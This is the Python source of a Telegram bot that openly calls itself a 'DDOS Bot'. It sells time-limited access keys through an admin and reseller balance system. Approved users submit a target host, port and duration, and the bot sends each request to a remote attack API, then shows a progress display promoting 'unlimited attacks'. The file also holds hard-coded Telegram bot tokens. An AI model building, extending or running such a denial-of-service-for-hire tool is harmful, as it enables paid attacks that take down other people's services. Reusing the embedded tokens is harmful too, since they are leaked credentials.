import telebot
from telebot import types
import time
from datetime import datetime, timedelta
import threading
import requests
import json
import random
import os

# Constants
TOKEN = ('8763471914:AAGhPRqy5q1Cwy9mLE3xB3QlWcJAs6CSAQU')
OWNER_ID = '6281757332'
admins = ['YOUR_ADMIN_ID1', 'YOUR_ADMIN_ID2']  # Add more admin IDs as needed
authorized_users = {}  # To be loaded from users.txt

# Attack API Configuration
API_URL = "http://your-api-server.com/api/attack"  # Change to your API endpoint
API_KEY = "your_api_key_here"  # Your API authentication key

# Cooldown tracking
cooldowns = {}
cooldown_duration = 0  # Default cooldown duration in seconds

# Files
LOG_FILE = 'log.txt'
USERS_FILE = 'users.txt'
ADMIN_BALANCE_FILE = 'admin_balance.txt'
MAX_ATTACK_TIME_FILE = 'max_attack_time.txt'
COOLDOWN_FILE = 'cooldown.txt'
KEY_PRICES_FILE = 'key_prices.txt'

# Initialize bot
bot = telebot.TeleBot('7419473242:AAHTCb_u1SnqL8TRVQw8E6_bmCmkWt6d4Y0')

# Load key prices
def load_key_prices():
    prices = {'day': 100, 'week': 500, 'month': 1500}  # Default prices
    try:
        with open(KEY_PRICES_FILE, 'r') as file:
            for line in file:
                key_type, price = line.strip().split(',')
                prices[key_type] = int(price)
    except FileNotFoundError:
        save_key_prices(prices)
    return prices

def save_key_prices(prices):
    with open(KEY_PRICES_FILE, 'w') as file:
        for key_type, price in prices.items():
            file.write(f"{key_type},{price}\n")

key_prices = load_key_prices()

# load authorized users
def load_authorized_users():
    try:
        with open(USERS_FILE, 'r') as file:
            for line in file:
                user_id, username, expiry = line.strip().split(',')
                authorized_users[int(user_id)] = {'username': username, 'expiry': expiry}
    except FileNotFoundError:
        pass

def save_authorized_users():
    with open(USERS_FILE, 'w') as file:
        for user_id, info in authorized_users.items():
            file.write(f"{user_id},{info['username']},{info['expiry']}\n")

# Load admin balances
def load_admin_balances():
    admin_balances = {}
    try:
        with open(ADMIN_BALANCE_FILE, 'r') as file:
            for line in file:
                admin_id, balance = line.strip().split(',')
                admin_balances[int(admin_id)] = int(balance)
    except FileNotFoundError:
        pass
    return admin_balances

def save_admin_balances(admin_balances):
    with open(ADMIN_BALANCE_FILE, 'w') as file:
        for admin_id, balance in admin_balances.items():
            file.write(f"{admin_id},{balance}\n")

# Load max attack time
def load_max_attack_time():
    try:
        with open(MAX_ATTACK_TIME_FILE, 'r') as file:
            return int(file.read().strip())
    except FileNotFoundError:
        return 500  # Default maximum attack time

def save_max_attack_time(max_time):
    with open(MAX_ATTACK_TIME_FILE, 'w') as file:
        file.write(str(max_time))

# Load cooldown duration
def load_cooldown_duration():
    try:
        with open(COOLDOWN_FILE, 'r') as file:
            return int(file.read().strip())
    except FileNotFoundError:
        return 0  # Default cooldown duration

def save_cooldown_duration(duration):
    with open(COOLDOWN_FILE, 'w') as file:
        file.write(str(duration))

admin_balances = load_admin_balances()
max_attack_time = load_max_attack_time()
cooldown_duration = load_cooldown_duration()

# Attack handling function with API integration
def send_attack_to_api(target, port, duration, method="VVIP"):
    """
    Send attack request to the API endpoint
    """
    try:
        # Prepare the payload
        payload = {
            "target": target,
            "port": int(port),
            "duration": int(duration),
            "method": method,
            "timestamp": datetime.now().isoformat()
        }
        
        # Headers for API authentication
        headers = {
            "Authorization": f"Bearer {API_KEY}",
            "Content-Type": "application/json"
        }
        
        # Send request to API
        response = requests.post(
            API_URL,
            json=payload,
            headers=headers,
            timeout=10
        )
        
        # Check if request was successful
        if response.status_code == 200:
            result = response.json()
            return True, result.get("message", "Attack initiated successfully")
        else:
            return False, f"API Error: {response.status_code} - {response.text}"
            
    except requests.exceptions.Timeout:
        return False, "API request timeout"
    except requests.exceptions.ConnectionError:
        return False, "Cannot connect to attack API server"
    except Exception as e:
        return False, f"Error sending attack: {str(e)}"

# Alternative: Direct attack simulation (if no API available)
def simulate_attack(target, port, duration):
    """
    Simulate attack locally (for testing without API)
    """
    def attack_thread():
        end_time = time.time() + duration
        attack_id = random.randint(10000, 99999)
        
        # Log attack start
        log_entry = f"[{datetime.now()}] Attack #{attack_id} started on {target}:{port} for {duration}s"
        with open(LOG_FILE, 'a') as f:
            f.write(log_entry + "\n")
        
        # Simulate attack duration
        while time.time() < end_time:
            remaining = int(end_time - time.time())
            if remaining % 10 == 0:  # Log every 10 seconds
                with open(LOG_FILE, 'a') as f:
                    f.write(f"[{datetime.now()}] Attack #{attack_id}: {remaining}s remaining\n")
            time.sleep(1)
        
        # Log attack end
        log_entry = f"[{datetime.now()}] Attack #{attack_id} completed on {target}:{port}"
        with open(LOG_FILE, 'a') as f:
            f.write(log_entry + "\n")
    
    # Start attack in background thread
    thread = threading.Thread(target=attack_thread)
    thread.start()
    return True, "Attack simulation started"

# Function to handle the main menu
@bot.message_handler(commands=['start', 'menu'])
def send_welcome(message):
    user_id = message.chat.id
    
    # Check if admin and has balance
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        admin_bal = admin_balances.get(user_id, 0)
        markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
        btn_attack = types.KeyboardButton('🚀 Attack')
        btn_admin = types.KeyboardButton('👑 Admin Panel')
        markup.row(btn_attack)
        btn_reseller = types.KeyboardButton('💼 ResellerShip')
        btn_info = types.KeyboardButton('ℹ️ My Info')
        markup.row(btn_reseller, btn_info)
        bot.send_message(message.chat.id, f"Welcome Admin! Your balance: {admin_bal} units", reply_markup=markup)
    else:
        markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
        btn_attack = types.KeyboardButton('🚀 Attack')
        markup.row(btn_attack)
        btn_reseller = types.KeyboardButton('💼 ResellerShip')
        btn_info = types.KeyboardButton('ℹ️ My Info')
        markup.row(btn_reseller, btn_info)
        bot.send_message(message.chat.id, "🎉 **Welcome to the DDOS Bot!** 🎉\n\n"
        "You're about to unlock powerful features, but before you can start, you'll need approval from an admin.\n\n"
        "To get started, simply reach out to an admin or the owner to gain access to the bot's full potential.\n\n"
        "🚀 **Excited to get started?** Contact an admin for approval and you'll be ready to go!\n"
        "👉 **Remember, only approved users can access the /attack command!**", reply_markup=markup)

# Function to handle admin panel
@bot.message_handler(func=lambda message: message.text == '👑 Admin Panel')
def admin_panel(message):
    user_id = message.chat.id
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        admin_bal = admin_balances.get(user_id, 0)
        markup = types.InlineKeyboardMarkup(row_width=2)
        btn_add_user = types.InlineKeyboardButton("➕ Add User", callback_data="admin_add_user")
        btn_remove_user = types.InlineKeyboardButton("❌ Remove User", callback_data="admin_remove_user")
        btn_view_users = types.InlineKeyboardButton("📋 View Users", callback_data="admin_view_users")
        btn_buy_keys = types.InlineKeyboardButton("🔑 Buy Keys", callback_data="admin_buy_keys")
        btn_recharge = types.InlineKeyboardButton("💳 Recharge Balance", callback_data="admin_recharge")
        markup.add(btn_add_user, btn_remove_user, btn_view_users, btn_buy_keys, btn_recharge)
        
        bot.send_message(message.chat.id, f"👑 Admin Panel\n\nYour Balance: {admin_bal} units\n\nSelect an option:", reply_markup=markup)
    else:
        bot.send_message(message.chat.id, "You don't have permission to access Admin Panel.")

# Callback handler for admin panel
@bot.callback_query_handler(func=lambda call: call.data.startswith('admin_'))
def handle_admin_callbacks(call):
    user_id = call.from_user.id
    
    if str(user_id) not in admins and str(user_id) != OWNER_ID:
        bot.answer_callback_query(call.id, "You don't have permission!")
        return
    
    if call.data == "admin_add_user":
        msg = bot.send_message(call.message.chat.id, "Enter user ID to add:")
        bot.register_next_step_handler(msg, process_admin_add_user)
    
    elif call.data == "admin_remove_user":
        msg = bot.send_message(call.message.chat.id, "Enter user ID to remove:")
        bot.register_next_step_handler(msg, process_admin_remove_user)
    
    elif call.data == "admin_view_users":
        view_all_users(call.message)
    
    elif call.data == "admin_buy_keys":
        show_key_prices(call.message)
    
    elif call.data == "admin_recharge":
        msg = bot.send_message(call.message.chat.id, "Enter amount to recharge your balance:")
        bot.register_next_step_handler(msg, process_admin_recharge)
    
    bot.answer_callback_query(call.id)

def process_admin_add_user(message):
    try:
        user_id = int(message.text.strip())
        admin_id = message.chat.id
        admin_bal = admin_balances.get(admin_id, 0)
        
        # Show key options
        markup = types.InlineKeyboardMarkup(row_width=3)
        for key_type, price in key_prices.items():
            if admin_bal >= price:
                markup.add(types.InlineKeyboardButton(f"{key_type.upper()} - {price} units", callback_data=f"buy_key_{key_type}_{user_id}"))
        
        if markup.keyboard:
            bot.send_message(message.chat.id, f"Select key type to purchase for user {user_id}:\nYour balance: {admin_bal} units", reply_markup=markup)
        else:
            bot.send_message(message.chat.id, f"Insufficient balance! Need at least {min(key_prices.values())} units. Please recharge first.")
    except ValueError:
        bot.send_message(message.chat.id, "Invalid user ID. Please enter a number.")

def process_admin_remove_user(message):
    try:
        user_id = int(message.text.strip())
        if user_id in authorized_users:
            del authorized_users[user_id]
            save_authorized_users()
            bot.send_message(message.chat.id, f"User {user_id} removed successfully!")
        else:
            bot.send_message(message.chat.id, "User not found in authorized list.")
    except ValueError:
        bot.send_message(message.chat.id, "Invalid user ID.")

def process_admin_recharge(message):
    try:
        amount = int(message.text.strip())
        if amount <= 0:
            bot.send_message(message.chat.id, "Amount must be positive!")
            return
        
        admin_id = message.chat.id
        if admin_id not in admin_balances:
            admin_balances[admin_id] = 0
        
        admin_balances[admin_id] += amount
        save_admin_balances(admin_balances)
        bot.send_message(message.chat.id, f"✅ Recharged {amount} units!\nNew balance: {admin_balances[admin_id]} units")
    except ValueError:
        bot.send_message(message.chat.id, "Invalid amount. Please enter a number.")

def show_key_prices(message):
    response = "🔑 **Key Prices** 🔑\n\n"
    for key_type, price in key_prices.items():
        response += f"📌 {key_type.upper()}: {price} units\n"
    response += "\nSelect a key type to purchase for users"
    bot.send_message(message.chat.id, response, parse_mode='Markdown')

def view_all_users(message):
    if not authorized_users:
        bot.send_message(message.chat.id, "No authorized users found.")
        return
    
    response = "📋 **Authorized Users** 📋\n\n"
    for user_id, info in authorized_users.items():
        response += f"🆔 ID: `{user_id}`\n"
        response += f"👤 Username: @{info['username']}\n"
        response += f"⏳ Expiry: {info['expiry']}\n"
        response += "─" * 20 + "\n"
        
        if len(response) > 3500:
            bot.send_message(message.chat.id, response, parse_mode='Markdown')
            response = ""
    
    if response:
        bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Callback for buying keys
@bot.callback_query_handler(func=lambda call: call.data.startswith('buy_key_'))
def process_buy_key(call):
    try:
        _, key_type, user_id = call.data.split('_')
        user_id = int(user_id)
        admin_id = call.from_user.id
        
        # Check if admin has enough balance
        if admin_id not in admin_balances:
            admin_balances[admin_id] = 0
        
        price = key_prices.get(key_type, 0)
        
        if admin_balances[admin_id] >= price:
            # Deduct from admin balance
            admin_balances[admin_id] -= price
            save_admin_balances(admin_balances)
            
            # Calculate expiry
            if key_type == 'day':
                expiry_date = (datetime.now() + timedelta(days=1)).strftime('%Y-%m-%d')
            elif key_type == 'week':
                expiry_date = (datetime.now() + timedelta(weeks=1)).strftime('%Y-%m-%d')
            elif key_type == 'month':
                expiry_date = (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d')
            else:
                expiry_date = (datetime.now() + timedelta(days=1)).strftime('%Y-%m-%d')
            
            # Get username
            try:
                username = bot.get_chat(user_id).username or str(user_id)
            except:
                username = str(user_id)
            
            # Add user to authorized list
            authorized_users[user_id] = {'username': username, 'expiry': expiry_date}
            save_authorized_users()
            
            # Notify admin
            bot.edit_message_text(
                f"✅ User approved successfully!\n\n"
                f"👤 User: @{username}\n"
                f"🆔 ID: {user_id}\n"
                f"🔑 Plan: {key_type.upper()}\n"
                f"💰 Cost: {price} units\n"
                f"💳 Your remaining balance: {admin_balances[admin_id]} units\n"
                f"⏳ Expiry: {expiry_date}",
                call.message.chat.id,
                call.message.message_id
            )
            
            # Notify user
            try:
                bot.send_message(user_id, f"✅ You have been approved!\n\n"
                                         f"🔑 Plan: {key_type.upper()}\n"
                                         f"⏳ Expiry: {expiry_date}\n"
                                         f"💡 You can now use the Attack button to start attacking!\n"
                                         f"🚀 Unlimited attacks with no balance limits!")
            except:
                pass
        else:
            bot.answer_callback_query(call.id, f"Insufficient balance! Need {price} units, you have {admin_balances[admin_id]} units")
    
    except Exception as e:
        bot.answer_callback_query(call.id, f"Error: {str(e)}")

# Function to handle attack button press
@bot.message_handler(func=lambda message: message.text == '🚀 Attack')
def attack_info(message):
    user_id = message.chat.id
    
    # Check if user is authorized and not expired
    if user_id in authorized_users:
        # Check expiry
        expiry_date = authorized_users[user_id]['expiry']
        if datetime.now() > datetime.strptime(expiry_date, '%Y-%m-%d'):
            bot.send_message(message.chat.id, "❌ Your approval has expired! Please contact an admin to renew.")
            return
            
        current_time = time.time()
        cooldown_end = cooldowns.get(user_id, 0)
        if current_time < cooldown_end:
            wait_time = cooldown_end - current_time
            bot.send_message(message.chat.id, f"You must wait {wait_time:.2f} seconds before initiating another attack.")
        else:
            bot.send_message(message.chat.id, "Please provide the details for the attack in the following format:\n<HOST> <PORT> <TIME>\n\nExample: 192.168.1.1 80 60")
            bot.register_next_step_handler(message, process_attack_details)
    else:
        response = """🚫 Unauthorized Access! 🚫

Oops! It seems like you don't have permission to use the attack command. To gain access and unleash the power of attacks, you can:

👉 Contact an Admin or the Owner for approval.
🌟 Purchase approval from an admin.
💬 Chat with an admin now and level up your capabilities!

🚀 Ready to supercharge your experience? Take action and get ready for powerful attacks!"""
        bot.send_message(message.chat.id, response)

# Function to process attack details
def process_attack_details(message):
    try:
        parts = message.text.split()
        if len(parts) != 3:
            bot.send_message(message.chat.id, "Invalid format. Please provide exactly: <HOST> <PORT> <TIME>")
            return
            
        target, port, duration = parts
        duration = int(duration)
        
        # Validate duration
        if duration <= 0:
            bot.send_message(message.chat.id, "Duration must be greater than 0 seconds.")
            return
            
        if duration > max_attack_time:
            bot.send_message(message.chat.id, f"Invalid time limit. The attack time must be less than or equal to {max_attack_time} seconds.")
            return
        
        # Validate port
        try:
            port = int(port)
            if port < 1 or port > 65535:
                bot.send_message(message.chat.id, "Invalid port number. Port must be between 1 and 65535.")
                return
        except ValueError:
            bot.send_message(message.chat.id, "Invalid port. Port must be a number.")
            return
        
        user_id = message.chat.id
        
        # Check expiry again
        expiry_date = authorized_users[user_id]['expiry']
        if datetime.now() > datetime.strptime(expiry_date, '%Y-%m-%d'):
            bot.send_message(message.chat.id, "❌ Your approval has expired! Please contact an admin to renew.")
            return
        
        # Set cooldown
        cooldowns[user_id] = time.time() + cooldown_duration
        
        # Send attack to API
        success, message_response = send_attack_to_api(target, port, duration)
        
        if success:
            # Log the attack
            log_attack(user_id, target, port, duration)
            # Start the attack visualization
            send_dynamic_dots(message.chat.id, duration, target, port)
        else:
            bot.send_message(message.chat.id, f"❌ Attack failed: {message_response}")
            
    except ValueError:
        bot.send_message(message.chat.id, "Invalid time format. Please enter a valid number for duration.")
    except Exception as e:
        bot.send_message(message.chat.id, f"An error occurred: {str(e)}")

def log_attack(user_id, target, port, duration):
    username = authorized_users[user_id]['username']
    with open(LOG_FILE, 'a') as file:
        file.write(f"{datetime.now()}: User {username} (ID: {user_id}) attacked {target}:{port} for {duration} seconds\n")

# Function to send dynamic dots message
def send_dynamic_dots(chat_id, duration, target, port):
    def dynamic_dots(message_id):
        max_dots = 7
        dots = ""
        end_time = time.time() + duration
        
        # Animation phases
        phases = ["Starting", "In Progress", "Ongoing", "Continuing", "Persisting", "Executing"]
        phase_index = 0
        phase_duration = duration / len(phases) if len(phases) > 0 else duration
        
        next_phase_time = time.time() + phase_duration
        
        while time.time() < end_time:
            elapsed = int(time.time() - (end_time - duration))
            remaining = int(end_time - time.time())
            
            # Update phase based on elapsed time
            if time.time() >= next_phase_time and phase_index < len(phases) - 1:
                phase_index += 1
                next_phase_time = time.time() + phase_duration
            
            # Animate dots
            dots = "." * ((elapsed % (max_dots * 2)) // 2 + 1)
            
            # Calculate percentage
            percentage = (elapsed / duration) * 100
            
            try:
                bot.edit_message_text(
                    f"🚀 Attack started successfully! 🚀\n\n"
                    f"🔹 Target: {target}:{port}\n"
                    f"⏱️ Duration: {duration}s\n"
                    f"📊 Elapsed: {elapsed}s | Remaining: {remaining}s\n"
                    f"📈 Progress: {percentage:.1f}%\n"
                    f"🔧 Method: VVIP || BOT\n"
                    f"🔥 Status: {phases[phase_index]}{dots}",
                    chat_id, message_id
                )
                time.sleep(1)  # Update every second
            except Exception as e:
                # Ignore edit errors if message is deleted or too many edits
                pass
        
        # Final message
        try:
            bot.edit_message_text(
                f"✅ Attack Completed Successfully! ✅\n\n"
                f"🔹 Target: {target}:{port}\n"
                f"⏱️ Total Duration: {duration}s\n"
                f"🔧 Method: VVIP || BOT\n"
                f"🎯 Status: Attack finished\n\n"
                f"💡 Start a new attack using the Attack button!",
                chat_id, message_id
            )
        except Exception as e:
            pass

    # Send initial message
    msg = bot.send_message(chat_id, 
        f"🚀 Attack started successfully! 🚀\n\n"
        f"🔹 Target: {target}:{port}\n"
        f"⏱️ Duration: {duration}s\n"
        f"🔧 Method: VVIP || BOT\n"
        f"🔥 Status: Attack is starting."
    )
    # Start thread to update the message with dots
    thread = threading.Thread(target=dynamic_dots, args=(msg.message_id,))
    thread.daemon = True
    thread.start()


# Function to handle resellership button press
@bot.message_handler(func=lambda message: message.text == '💼 ResellerShip')
def resellership_info(message):
    bot.send_message(message.chat.id, "Contact for reseller ship.")

# Function to handle "ℹ️ My Info" button press
@bot.message_handler(func=lambda message: message.text == 'ℹ️ My Info')
def my_info(message):
    user_id = message.from_user.id
    role = "User"
    if str(user_id) == OWNER_ID:
        role = "🚀OWNER🚀"
    elif str(user_id) in admins:
        role = "Admin"

    if user_id in authorized_users:
        user_info = authorized_users[user_id]
        username = user_info['username']
        expiry_date = user_info['expiry']
        response = (f"👤 User Info 👤\n\n"
                    f"🔖 Role: {role}\n"
                    f"🆔 User ID: `{user_id}`\n"
                    f"👤 Username: @{username}\n"
                    f"⏳ Approval Expiry: {expiry_date}\n"
                    f"🚀 Attacks: Unlimited (No balance limits)")
    else:
        username = message.from_user.username if message.from_user.username else "Not Available"
        admin_bal = admin_balances.get(user_id, 0) if (str(user_id) in admins or str(user_id) == OWNER_ID) else 0
        if role != "User":
            response = (f"👤 Admin Info 👤\n\n"
                        f"🔖 Role: {role}\n"
                        f"🆔 User ID: `{user_id}`\n"
                        f"👤 Username: @{username}\n"
                        f"💰 Admin Balance: {admin_bal} units")
        else:
            response = (f"👤 User Info 👤\n\n"
                        f"🔖 Role: {role}\n"
                        f"🆔 User ID: `{user_id}`\n"
                        f"👤 Username: @{username}\n"
                        f"⏳ Approval Expiry: Not Applicable")
    bot.send_message(message.chat.id, response, parse_mode='Markdown')

# Owner commands
@bot.message_handler(commands=['setkeyprice'])
def set_key_price(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "Enter key type and price (e.g., day 100):")
        bot.register_next_step_handler(msg, process_set_key_price)
    else:
        bot.send_message(message.chat.id, "Only owner can use this command.")

def process_set_key_price(message):
    try:
        key_type, price = message.text.split()
        price = int(price)
        
        if key_type not in ['day', 'week', 'month']:
            bot.send_message(message.chat.id, "Invalid key type. Use: day, week, or month")
            return
        
        key_prices[key_type] = price
        save_key_prices(key_prices)
        bot.send_message(message.chat.id, f"✅ {key_type.upper()} key price set to {price} units")
    except:
        bot.send_message(message.chat.id, "Invalid format. Use: day 100")

@bot.message_handler(commands=['addadminbalance'])
def add_admin_balance(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "Enter admin ID and amount to add (e.g., 123456789 1000):")
        bot.register_next_step_handler(msg, process_add_admin_balance)
    else:
        bot.send_message(message.chat.id, "Only owner can use this command.")

def process_add_admin_balance(message):
    try:
        admin_id, amount = message.text.split()
        admin_id = int(admin_id)
        amount = int(amount)
        
        if admin_id not in admin_balances:
            admin_balances[admin_id] = 0
        
        admin_balances[admin_id] += amount
        save_admin_balances(admin_balances)
        bot.send_message(message.chat.id, f"✅ Added {amount} units to admin {admin_id}\nNew balance: {admin_balances[admin_id]} units")
    except:
        bot.send_message(message.chat.id, "Invalid format. Use: admin_id amount")

@bot.message_handler(commands=['removeadminbalance'])
def remove_admin_balance(message):
    if str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "Enter admin ID and amount to remove (e.g., 123456789 500):")
        bot.register_next_step_handler(msg, process_remove_admin_balance)
    else:
        bot.send_message(message.chat.id, "Only owner can use this command.")

def process_remove_admin_balance(message):
    try:
        admin_id, amount = message.text.split()
        admin_id = int(admin_id)
        amount = int(amount)
        
        if admin_id in admin_balances:
            admin_balances[admin_id] = max(0, admin_balances[admin_id] - amount)
            save_admin_balances(admin_balances)
            bot.send_message(message.chat.id, f"✅ Removed {amount} units from admin {admin_id}\nNew balance: {admin_balances[admin_id]} units")
        else:
            bot.send_message(message.chat.id, "Admin not found in balance records.")
    except:
        bot.send_message(message.chat.id, "Invalid format.")

@bot.message_handler(commands=['setmaxattacktime'])
def set_max_attack_time(message):
    if message.from_user.id in admins or str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "Please specify the new maximum attack time (in seconds).")
        bot.register_next_step_handler(msg, process_max_attack_time)
    else:
        bot.send_message(message.chat.id, "You do not have permission to use this command.")

def process_max_attack_time(message):
    try:
        global max_attack_time
        max_attack_time = int(message.text)
        save_max_attack_time(max_attack_time)
        bot.send_message(message.chat.id, f"Maximum attack time set to {max_attack_time} seconds.")
    except ValueError:
        bot.send_message(message.chat.id, "Invalid input. Please enter a number.")

@bot.message_handler(commands=['setcooldown'])
def set_cooldown_duration(message):
    if message.from_user.id in admins or str(message.from_user.id) == OWNER_ID:
        msg = bot.send_message(message.chat.id, "Please specify the new cooldown duration (in seconds).")
        bot.register_next_step_handler(msg, process_cooldown_duration)
    else:
        bot.send_message(message.chat.id, "You do not have permission to use this command.")

def process_cooldown_duration(message):
    try:
        global cooldown_duration
        cooldown_duration = int(message.text)
        save_cooldown_duration(cooldown_duration)
        bot.send_message(message.chat.id, f"Cooldown duration set to {cooldown_duration} seconds.")
    except ValueError:
        bot.send_message(message.chat.id, "Invalid input. Please enter a number.")

@bot.message_handler(commands=['viewlogs'])
def view_logs(message):
    if message.from_user.id in admins or str(message.from_user.id) == OWNER_ID:
        try:
            with open(LOG_FILE, 'r') as file:
                logs = file.readlines()
                if logs:
                    log_text = "".join(logs[-20:])
                    if len(log_text) > 4000:
                        for i in range(0, len(log_text), 4000):
                            bot.send_message(message.chat.id, log_text[i:i+4000])
                    else:
                        bot.send_message(message.chat.id, f"📋 Last 20 Log Entries:\n\n{log_text}")
                else:
                    bot.send_message(message.chat.id, "Log file is empty.")
        except FileNotFoundError:
            bot.send_message(message.chat.id, "Log file not found.")
    else:
        bot.send_message(message.chat.id, "You do not have permission to use this command.")

@bot.message_handler(commands=['allusers'])
def all_users(message):
    if message.from_user.id in admins or str(message.from_user.id) == OWNER_ID:
        if authorized_users:
            response = "📋 List of all authorized users:\n\n"
            for user_id, info in authorized_users.items():
                response += f"🆔 User ID: `{user_id}`\n"
                response += f"👤 Username: @{info['username']}\n"
                response += f"⏳ Approval Expiry: {info['expiry']}\n\n"
                
                if len(response) > 4000:
                    bot.send_message(message.chat.id, response, parse_mode='Markdown')
                    response = ""
                    
            if response:
                bot.send_message(message.chat.id, response, parse_mode='Markdown')
        else:
            bot.send_message(message.chat.id, "No authorized users found.")
    else:
        bot.send_message(message.chat.id, "You don't have permission to use this command.")

@bot.message_handler(commands=['adminbalance'])
def check_admin_balance(message):
    user_id = message.chat.id
    if str(user_id) in admins or str(user_id) == OWNER_ID:
        balance = admin_balances.get(user_id, 0)
        bot.send_message(message.chat.id, f"💰 Your admin balance: {balance} units")
    else:
        bot.send_message(message.chat.id, "You are not an admin.")

# Load initial data
load_authorized_users()

# Start polling with error handling
while True:
    try:
        print("Bot started successfully!")
        print("Users can attack unlimited times once approved")
        bot.infinity_polling(timeout=60, long_polling_timeout=60)
    except Exception as e:
        print(f"Error: {e}")
        time.sleep(15)